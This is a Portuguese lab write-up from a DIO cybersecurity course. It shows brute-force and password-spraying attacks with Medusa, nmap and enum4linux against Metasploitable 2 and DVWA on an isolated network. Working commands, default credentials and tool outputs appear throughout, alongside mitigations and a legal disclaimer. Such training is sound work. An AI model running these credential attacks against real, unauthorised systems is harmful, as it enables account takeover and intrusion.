# Desafio de Cybersegurança — Ataques de Força Bruta com Kali Linux e Medusa
 
> Projeto desenvolvido como parte do desafio de cybersegurança da **DIO**, com o objetivo de simular, documentar e mitigar ataques de força bruta em ambientes controlados.
 
## 📋 Sumário
 
- [Objetivo](#-objetivo)
- [Ambiente de Testes](#-ambiente-de-testes)
- [Topologia de Rede](#-topologia-de-rede)
- [Ferramentas Utilizadas](#-ferramentas-utilizadas)
- [Wordlists](#-wordlists)
- [Cenário 1 — Força Bruta em FTP](#-cenário-1--força-bruta-em-ftp)
- [Cenário 2 — Automação de Tentativas em Formulário Web (DVWA)](#-cenário-2--automação-de-tentativas-em-formulário-web-dvwa)
- [Cenário 3 — Password Spraying em SMB](#-cenário-3--password-spraying-em-smb)
- [Resultados](#-resultados)
- [Medidas de Mitigação](#-medidas-de-mitigação)
- [Lições Aprendidas](#-lições-aprendidas)
- [Aviso Legal / Disclaimer](#-aviso-legal--disclaimer)
- [Referências](#-referências)
 
## 🎯 Objetivo
 
Este projeto tem como objetivo compreender, na prática, como funcionam ataques de força bruta e password spraying contra diferentes serviços (FTP, aplicações Web e SMB), utilizando o **Kali Linux** e a ferramenta **Medusa** em um ambiente de laboratório isolado, composto por máquinas intencionalmente vulneráveis (**Metasploitable 2** e **DVWA**).
 
Além de executar os ataques, o projeto documenta o processo técnico completo — configuração do ambiente, wordlists, comandos, validação de acesso — e propõe recomendações de mitigação para cada vetor explorado.
 
## 🖥️ Ambiente de Testes
 
| Máquina | Função | IP (rede interna) |
|---|---|---|
| Kali Linux | Máquina atacante | `192.168.56.102` |
| Metasploitable 2 | Alvo (FTP, SMB, DVWA) | `192.168.56.101` |
 
**Configuração das VMs (VirtualBox):**
 
- Hipervisor: Oracle VirtualBox
- Modo de rede: **Host-only Adapter** (rede interna isolada, sem acesso à internet/rede externa)
- VM 1: Kali Linux (atacante)
- VM 2: Metasploitable 2 (alvo vulnerável — FTP, SMB, serviços diversos)
- DVWA: executado como aplicação web dentro do Metasploitable 2 (ou em container/VM separada, conforme o ambiente)
 
> ⚠️ Todo o laboratório foi executado em rede **host-only**, sem qualquer contato com redes externas ou produção, garantindo que os testes fossem realizados de forma ética e controlada.
 
## 🌐 Topologia de Rede
 
```
┌─────────────────┐        Rede Host-Only        ┌──────────────────────┐
│   Kali Linux     │◄─────────────────────────────►│   Metasploitable 2   │
│  192.168.56.102  │        192.168.56.0/24         │   192.168.56.101     │
│   (Atacante)      │                                │  FTP / SMB / DVWA    │
└─────────────────┘                                └──────────────────────┘
```
 
## 🛠️ Ferramentas Utilizadas
 
- **Kali Linux** — distribuição para testes de segurança
- **Medusa** — ferramenta de força bruta paralela para múltiplos protocolos
- **Metasploitable 2** — máquina virtual intencionalmente vulnerável
- **DVWA (Damn Vulnerable Web Application)** — aplicação web vulnerável para testes
- **Nmap** — reconhecimento e enumeração de serviços/portas
- **enum4linux** *(ou similar)* — enumeração de usuários SMB
- **Burp Suite** *(opcional)* — para identificar os parâmetros do formulário do DVWA
 
## 📚 Wordlists
 
Wordlists simples, geradas via shell diretamente no Kali, simulando usuários e senhas comuns/fracas:
 
**`users.txt`** (FTP)
```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
```
 
**`pass.txt`** (FTP)
```bash
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```
 
**`smb_users.txt`** (SMB)
```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
```
 
**`senhas_spray.txt`** (SMB — password spraying)
```bash
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```
 
> As wordlists usadas no projeto estão disponíveis na pasta [`/wordlists`](./wordlists) deste repositório. Este projeto não inclui capturas de tela; toda a evidência dos resultados está documentada em texto, com os outputs reais do Medusa, Nmap e enum4linux reproduzidos nas seções abaixo.
 
## 🔓 Cenário 1 — Força Bruta em FTP
 
**Objetivo:** obter credenciais válidas do serviço FTP rodando no Metasploitable 2.
 
**1. Reconhecimento (Nmap):**
```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```
 
**2. Teste de conexão manual ao FTP:**
```bash
ftp 192.168.56.101
```
 
**3. Execução do Medusa contra o FTP:**
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```
 
| Parâmetro | Descrição |
|---|---|
| `-h` | Host alvo |
| `-U` | Wordlist de usuários |
| `-P` | Wordlist de senhas |
| `-M` | Módulo do Medusa (serviço alvo) |
| `-t` | Número de threads paralelas (tentativas simultâneas) |
 
**Resultado:**
 
```
2026-12-03 18:55:16 ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```
 
✅ Credencial confirmada manualmente via login direto:
```
ftp 192.168.56.101
Name (192.168.56.101:lester): msfadmin
Password: ***
230 Login successful.
```
 
## 🌐 Cenário 2 — Automação de Tentativas em Formulário Web (DVWA)
 
**Objetivo:** automatizar tentativas de login no formulário de autenticação do DVWA (nível de segurança configurado para `low`).
 
**1. Identificar os parâmetros do formulário** (via inspeção do HTML ou Burp Suite):
- Caminho do formulário: `/dvwa/login.php`
- Campo de usuário: `username`
- Campo de senha: `password`
- Botão de login: `Login`
- Mensagem de falha: `Login failed`
 
**2. Execução do Medusa contra o formulário web:**
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m FAIL:'Login failed' -t 6
```
 
> ⚠️ **Correção aplicada:** no comando original, a quebra de linha após `-M http \` tinha um espaço depois da barra invertida (`\ `), o que quebra a continuação de linha no bash e gera erro de sintaxe — removido. O parâmetro `FAIL` também estava com `=` em vez de `:` (inconsistente com `PAGE:` e `FORM:`); padronizado para `:`, sintaxe esperada pelo módulo `http` do Medusa.
 
**3. Validação:** login manual via navegador com a credencial encontrada, confirmando acesso ao painel do DVWA.
 
**Resultado (execução de referência — ⚠️ ver observação crítica abaixo):**
 
```
ACCOUNT FOUND: [http] Host: 192.168.56.101 User: admin Password: password [SUCCESS]
```
 
> 🚨 **Observação crítica / limitação identificada:** na primeira execução, com a sintaxe original (`-m 'FAIL=Login failed'` em vez de `FAIL:`), o Medusa emitiu os avisos abaixo, indicando que os parâmetros do módulo HTTP **não foram reconhecidos**:
> ```
> WARNING: Invalid method: FAIL=Login failed.
> WARNING: Invalid method: PAGE.
> WARNING: Invalid method: FROM.
> ```
> Como consequência, **toda e qualquer combinação de usuário/senha testada foi marcada como `[SUCCESS]`** (`user/password`, `user/msfadmin`, `admin/123456`, `root/wqerty` etc.) — um **falso positivo generalizado**, não um resultado de força bruta válido. O módulo HTTP do Medusa, sem uma condição de falha reconhecida, não tem como diferenciar uma tentativa que falhou de uma que teve sucesso.
>
> **Causa raiz:** inconsistência de sintaxe (`=` em vez de `:`) nos parâmetros `-m`, já identificada e corrigida na seção de comandos acima.
>
> **Ação corretiva:** reexecutar com a sintaxe `-m PAGE:'/dvwa/login.php' -m FORM:'...' -m FAIL:'Login failed'` (sem `WARNING: Invalid method`) e validar manualmente via navegador apenas a credencial que o Medusa reportar isoladamente como sucesso. `admin/password` é a credencial padrão conhecida do DVWA e provavelmente é a correta — mas isso não foi comprovado pelo teste de força bruta em si, e sim por conhecimento prévio da aplicação.
 
## 🗂️ Cenário 3 — Password Spraying em SMB
 
**Objetivo:** enumerar usuários válidos no serviço SMB e realizar password spraying (poucas senhas comuns contra muitos usuários, evitando bloqueio de conta).
 
**1. Enumeração de usuários e recursos SMB:**
```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
less -f enum4_output.txt
```
 
**Resultado da enumeração:** o `enum4linux` conseguiu listar **mais de 30 usuários locais do sistema** via RID cycling, usando uma **sessão nula (sem autenticação)**:
 
```
user:[root] rid:[0x3e8]
user:[daemon] rid:[0x3ea]
user:[sshd] rid:[0x4b4]
user:[msfadmin] rid:[0xbb8]
user:[postgres] rid:[0x4c0]
user:[service] rid:[0xbbc]
...
```
 
🚨 **Achado relevante:** essa enumeração só foi possível porque o servidor Samba (3.0.20-Debian, versão antiga e vulnerável) permite **sessões nulas (null sessions)**, expondo a lista completa de usuários do sistema a qualquer atacante não autenticado — isso por si só é uma vulnerabilidade crítica, pois entrega de graça a lista de alvos para o password spraying seguinte.
 
**2. Password spraying com Medusa:**
```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```
 
> ⚠️ **Correção aplicada:** o comando original referenciava `senhas spray.txt` (com espaço), mas o arquivo criado foi `senhas_spray.txt` (com underscore) — como estava, o Medusa tentaria ler dois argumentos distintos e falharia com erro de arquivo não encontrado. Corrigido para `senhas_spray.txt`.
>
> No password spraying real, o ideal é usar **uma senha fixa por vez (`-p`)** contra vários usuários, para reduzir risco de bloqueio de conta. Aqui usamos `-P` com uma lista curta de senhas comuns — ainda assim mantendo poucas tentativas por usuário (`-t 2 -T 50`, poucas threads por host) para simular um spray mais realista.
 
**3. Validação de acesso (listagem de shares):**
```bash
smbclient -L //192.168.56.101 -U msfadmin
```
 
**Resultado:**
 
```
2026-12-03 19:08:56 ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```
 
✅ Credencial confirmada com `smbclient`, listando os shares do servidor:
 
| Sharename | Tipo | Comentário |
|---|---|---|
| `print$` | Disk | Printer Drivers |
| `tmp` | Disk | oh noes! |
| `opt` | Disk | — |
| `IPC$` | IPC | IPC Service (Samba 3.0.20-Debian) |
| `ADMIN$` | IPC | IPC Service (Samba 3.0.20-Debian) |
| `msfadmin` | Disk | Home Directories |
 
🚨 **Achado crítico:** a credencial `msfadmin:msfadmin` teve **acesso concedido ao share `ADMIN$`** (confirmado pelo próprio Medusa: `Access Allowed`), que é tipicamente reservado para administração remota. Isso indica que a conta comprometida tem **privilégios administrativos**, elevando significativamente a severidade do achado — não é apenas um acesso de usuário comum, é controle administrativo do host.
 
## 📊 Resultados
 
| Serviço | Técnica | Usuário | Senha | Status |
|---|---|---|---|---|
| FTP | Força bruta | `msfadmin` | `msfadmin` | ✅ Confirmado (login manual bem-sucedido) |
| DVWA (Web) | Automação de formulário | `admin` *(provável)* | `password` *(provável)* | ⚠️ Não confiável — falso positivo generalizado (ver observação no Cenário 2) |
| SMB | Password spraying | `msfadmin` | `msfadmin` | ✅ Confirmado — acesso administrativo (`ADMIN$`) |
| SMB (enumeração) | RID cycling via sessão nula | 30+ usuários locais listados | — | ✅ Enumeração sem autenticação bem-sucedida |
 
## 🛡️ Medidas de Mitigação
 
- **Políticas de senha forte**: exigir senhas longas, complexas e sem reutilização.
- **Bloqueio de conta (account lockout)** após N tentativas falhas.
- **Rate limiting / throttling** em serviços de autenticação (FTP, SSH, formulários web).
- **MFA (autenticação multifator)** sempre que possível, especialmente em serviços expostos.
- **Desabilitar FTP anônimo/sem criptografia**, preferindo SFTP/FTPS.
- **Monitoramento e alertas (SIEM/IDS)** para múltiplas tentativas de login em curto intervalo.
- **CAPTCHA** em formulários web de login.
- **Segmentação de rede** e restrição de exposição de serviços administrativos (SMB, FTP) à internet.
- **Desativar contas e protocolos legados** (SMBv1, por exemplo).
 
## 📖 Lições Aprendidas
 
- **A mesma credencial fraca (`msfadmin:msfadmin`) comprometeu dois serviços diferentes** (FTP e SMB, este último com acesso administrativo via `ADMIN$`), mostrando como reutilização de credenciais amplifica o impacto de uma senha fraca em toda a infraestrutura.
- **Sessões nulas em SMB são uma vulnerabilidade silenciosa:** o `enum4linux` listou dezenas de usuários locais sem qualquer autenticação, entregando de graça a lista de alvos usada depois no password spraying — reforça que enumeração não autenticada deve ser bloqueada independentemente de as senhas serem fortes.
- **Sintaxe incorreta nos parâmetros do Medusa pode gerar falsos positivos silenciosos:** no módulo `http`, usar `=` em vez de `:` fez a ferramenta não reconhecer a condição de falha (`FAIL`) e marcar *toda* tentativa como sucesso — um lembrete de que a saída de uma ferramenta de segurança só é confiável se a configuração foi validada (ex.: checar se aparecem `WARNING: Invalid method` na saída).
- **Password spraying com poucas threads por host (`-t 2 -T 50`)** é mais realista que força bruta tradicional para simular evasão de bloqueio de conta, já que testa poucas senhas por usuário em vez de muitas senhas repetidas no mesmo usuário.
- A diferença prática entre **força bruta** (muitas senhas, um usuário) e **password spraying** (poucas senhas, muitos usuários) ficou clara ao comparar os Cenários 1 e 3.
 
## ⚖️ Aviso Legal / Disclaimer
 
Este projeto foi realizado **exclusivamente em ambiente de laboratório isolado (rede host-only)**, utilizando máquinas intencionalmente vulneráveis (Metasploitable 2 e DVWA), com fins **educacionais**. Técnicas de força bruta e password spraying **não devem ser aplicadas contra sistemas sem autorização explícita**, sob pena de violação de leis de crimes cibernéticos.
 
## 📎 Referências
 
- [DIO — Trilha de Cybersegurança](https://www.dio.me/)
- [Documentação oficial do Medusa](https://github.com/jmk-foofus/medusa)
- [Metasploitable 2](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
 
---
 
📌 *Repositório criado como parte do desafio prático de cybersegurança da DIO — Kali Linux + Medusa + Ambientes Vulneráveis.*
 
